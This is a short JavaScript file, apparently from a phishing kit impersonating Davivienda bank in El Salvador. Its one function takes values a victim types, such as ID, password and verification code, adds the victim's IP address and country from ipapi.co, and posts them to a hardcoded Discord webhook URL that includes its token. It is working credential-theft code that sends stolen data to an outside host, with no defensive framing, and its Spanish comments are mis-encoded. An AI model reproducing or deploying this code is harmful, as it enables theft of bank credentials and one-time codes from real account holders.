const WEBHOOK_URL = "https://discord.com/api/webhooks/1484796097342738554/hiE0lMndcLlm1vzZ2ST0XbU2PAaR68wq-wgi8dJ71LjaiMynd8_bs7wRdWdYOqfkrNSa";

/**
 * EnvÃ­a un mensaje al webhook de Discord con IP y paÃ­s
 * @param {string} tipo - Tipo de dato (ej: "ID", "ContraseÃ±a", "CÃ³digo", etc.)
 * @param {string} valor - Valor ingresado por el usuario
 * @returns {Promise}
 */
function enviarAlWebhook(tipo, valor) {
  return fetch("https://ipapi.co/json/")
    .then(res => res.json())
    .then(data => {
      const ip = data.ip || "IP desconocida";
      const pais = data.country_name || "PaÃ­s desconocido";
      const mensaje = `ðŸ”Davivienda Salvador:\n${tipo}: ${valor}\nðŸŒ IP: ${ip}\nðŸŒŽ PaÃ­s: ${pais}`;

      return fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    })
    .catch(() => {
      const mensaje = `ðŸ”Davivienda Salvador:\n${tipo}: ${valor}\nðŸŒ IP/Pais no disponible`;
      return fetch(WEBHOOK_URL, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ content: mensaje })
      });
    });
}